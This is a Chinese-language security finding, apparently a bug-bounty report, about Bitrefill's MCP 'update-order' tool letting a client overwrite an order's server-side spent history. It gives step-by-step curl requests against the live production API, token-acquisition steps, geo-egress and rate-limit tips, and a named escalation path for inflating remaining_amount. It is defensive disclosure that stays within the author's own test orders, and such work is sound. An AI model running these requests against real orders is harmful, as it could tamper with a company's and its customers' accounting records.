# Bitrefill MCP update-order：订单记账字段无取值校验，客户端可整体覆盖 spent 历史

## 一句话结论

`POST https://api.bitrefill.com/mcp` 的 `tools/call → update-order` 是一个**真实可写的订单级记账写面**：除 `order_id` 外只接受 `remaining_amount`（number，schema 仅 `minimum:0`、无 `maximum`）与 `is_archived`（boolean）两个字段，且服务端不复核取值语义 —— 传 `remaining_amount=0` 即把该订单服务端 `spentHistory` 从 `[]` **整体替换**为单条 `{amount:10,_id:<新生成ObjectId>}` 记录（工具描述自承 "will replace the existing spent history with a single entry"）。两个字段均经独立 www 订单接口逐字段回读确认真实落库，不是仅 MCP 回显。

> 边界（诚实口径）：只影响订单元数据与使用记账，**不改变商品、投递邮箱、订单状态、交付物与支付状态，也不产生余额**。跨账号归属校验与 `remaining_amount` 上界属未测非阴性（本轮只用自建订单），故定级 **medium**，不主张「可跨租户篡改」或「可直接取卡」。

## 前置条件

1. **一个自有 Bitrefill 账号的 MCP 令牌（12 工具集）**：经 `authorization_code` 换取；或走 OAuth DCR 自助链（`POST /oauth/mcp/register` 匿名注册 → `POST /oauth/mcp/token` → `/cli/login` + `/cli/verify`）取得。令牌 TTL 约 6h。
2. **该令牌主体名下的一张自有订单**（24 位 hex ObjectId）。最省事的造法：用 Personal Bearer 建一张 0 价测试商品发票（`product_id=test-gift-card-code`，`payment_method=balance`，`auto_pay=true`），响应直接回 `order_id` / `accessToken` / `pin`。
3. **美国出口**：发请求前 `GET https://www.bitrefill.com/cdn-cgi/trace` 必须 `loc=US`，否则订单域/发票域会地域拦截，是最常见的假阴性来源。
4. curl（HTTP/2），串行间隔 ≥5~6s。

## 复现步骤

### 0) 出口自检 + 令牌自检

```bash
curl -sS --noproxy '*' https://www.bitrefill.com/cdn-cgi/trace | grep -E '^(ip|loc|colo)='
# 期望 loc=US

# 令牌有效性：tools/list 应返回 12 个工具（约 22.6KB）
curl -sS --noproxy '*' -X POST https://api.bitrefill.com/mcp \
  -H "Authorization: Bearer $MCP_TOKEN" \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/list","params":{}}' | head -c 400
```

### 1) 取订单基线（写前快照，必须有）

```bash
OID='<OWN_ORDER_ID_24HEX>'
AT='<OWN_ORDER_ACCESS_TOKEN>'
curl -sS --noproxy '*' -o order_base.json -w '%{http_code} %{size_download}\n' \
  "https://www.bitrefill.com/api/accounts/order/$OID?accessToken=$AT"
# 期望 200 / ~3.8KB；记录 status / spentHistory / remaining_amount / is_archived
# 本次基线：status=delivered, spentHistory=[], remaining_amount=null, is_archived=null
```

### 2) 只带 order_id → 具名拒绝（证明写字段白名单只有两个）

```bash
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' \
  -X POST https://api.bitrefill.com/mcp \
  -H "Authorization: Bearer $MCP_TOKEN" \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -d "{\"jsonrpc\":\"2.0\",\"id\":2,\"method\":\"tools/call\",\"params\":{\"name\":\"update-order\",\"arguments\":{\"order_id\":\"$OID\"}}}"
```

**判据**：`200 / 218B`，`isError:true`，正文：

```
error: "At least one update field must be provided: remaining_amount or is_archived"
code: INVALID_INPUT
```

### 3) is_archived 真实落库

```bash
curl -sS --noproxy '*' -X POST https://api.bitrefill.com/mcp \
  -H "Authorization: Bearer $MCP_TOKEN" -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -d "{\"jsonrpc\":\"2.0\",\"id\":3,\"method\":\"tools/call\",\"params\":{\"name\":\"update-order\",\"arguments\":{\"order_id\":\"$OID\",\"is_archived\":true}}}"
```

**判据**：`200 / 853B`，回显 `is_archived: true`，并回吐 `access_link`（含 accessToken）与 `redemption_info.pin` 明文。
**必须做独立回读**（否则无法区分「只回显」与「真落库」）：

```bash
curl -sS --noproxy '*' -o order_after_u2.json \
  "https://www.bitrefill.com/api/accounts/order/$OID?accessToken=$AT"
diff <(jq -S . order_base.json) <(jq -S . order_after_u2.json)
# 期望：仅 is_archived null→true（以及 invoiceTimeLeft 自然递减）
```

### 4) remaining_amount 整体覆盖 spent 历史（关键一步）

```bash
curl -sS --noproxy '*' -X POST https://api.bitrefill.com/mcp \
  -H "Authorization: Bearer $MCP_TOKEN" -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -d "{\"jsonrpc\":\"2.0\",\"id\":4,\"method\":\"tools/call\",\"params\":{\"name\":\"update-order\",\"arguments\":{\"order_id\":\"$OID\",\"remaining_amount\":0}}}"
```

**判据**：`200 / 950B`，回显 `remaining_amount: 0` + `spent_history[1]{id, amount, time}`。
独立回读（`order_after_u3.json`）应看到：

```diff
- "spentHistory": []
+ "spentHistory": [{"amount":10,"time":"<now>","_id":"<new 24hex ObjectId>","created_time":"<now>"}]
- "remaining_amount": null
+ "remaining_amount": 0
```

其余字段零变化、pin 与交付物不受影响 ⇒ **客户端用一个数字即可整体替换服务端订单的 spent 历史，并由服务端新生成 ObjectId**。

### 5) 不存在 id → 具名解析失败（排除静默成功）

```bash
curl -sS --noproxy '*' -X POST https://api.bitrefill.com/mcp \
  -H "Authorization: Bearer $MCP_TOKEN" -H 'Content-Type: application/json' \
  -H 'Accept: application/json, text/event-stream' \
  -d '{"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"update-order","arguments":{"order_id":"6af2ffffffffffffffffffff","is_archived":false}}}'
```

**判据**：`200 / 159B`，`error: Order not found` / `code: RESOURCE_NOT_FOUND`，`isError:true`。

## 契约判据（从 tools/list 原文核）

`update-order` 的 `inputSchema`：

```json
{
  "required": ["order_id"],
  "properties": {
    "order_id":         {"type": "string"},
    "remaining_amount": {"type": "number", "minimum": 0},
    "is_archived":      {"type": "boolean"}
  }
}
```

- 无 `maximum` → 上界无 schema 层约束（服务端是否另有校验未测）。
- **无** `product_id` / `package_id` / `value` / `email` / `status` / `delivered` 任何字段位 ⇒ 经该工具「改商品 / 改投递邮箱 / 改订单状态」在契约层不可行，不要朝这个方向重复投入。

## 证伪条件（逐条反向实测过）

| 假设 | 反向实测结果 |
|---|---|
| 只带 order_id 也能写入（写字段不止两个） | 218B 具名 `INVALID_INPUT`，不成立 |
| 字段只在 MCP 回显变化、www 订单对象不变 | 两次独立回读均逐字段确认落库，不成立 |
| 写剩余金额不产生 spentHistory 记录 | 实测新增单条 `amount=10` + 新 ObjectId，不成立 |
| 不存在的 id 返回 200 成功（归属/解析校验缺失） | `RESOURCE_NOT_FOUND`，不成立 |

## 影响边界与升级条件（不要夸大）

已确证：
- `update-order` 是真写面，`remaining_amount` 无 schema 上界，`spentHistory` 可被单条记录整体替换（丢历史）。
- 响应回吐 `access_link`（含 accessToken）与明文 `pin`。

未确证（未测非阴性，不得当结论引用）：
- (a) 跨账号归属校验：是否按令牌主体限制 order_id 未实测（也不应拿他人订单测）。
- (b) `remaining_amount` 上界：若能设远大于面值且被退款/余额/redeem 侧采信，存在记账放大风险 —— **这是唯一的升级路径**，验证它才可能升 high。
- (c) 负数/字符串/NaN/Infinity：schema `minimum:0` 应挡负数，未逐值发。

## 失败时的常见原因

- **非美国出口** → 订单/发票域地域拦截或 Cloudflare 挑战；先 `/cdn-cgi/trace` 确认 `loc=US`。
- **令牌不是 12 工具集 / 已过 6h TTL** → `tools/list` 返回条数不足或 401；重新走 `authorization_code` 或 DCR 链取新令牌。
- **order_id 不属于该令牌主体** → 可能回 `RESOURCE_NOT_FOUND`（这正是归属校验的未知面，不要当成漏洞）。
- **只看了 MCP 响应就下结论** → 必须用 www `GET /api/accounts/order/{id}?accessToken=` 做独立回读 + 逐字段 diff，否则「仅回显」与「真落库」无法区分。
- **请求过快** → 429/挑战；串行 ≥5~6s。
- **拿真实付费订单做写测试** → 会污染真实记账；一律用 0 价测试商品自建单。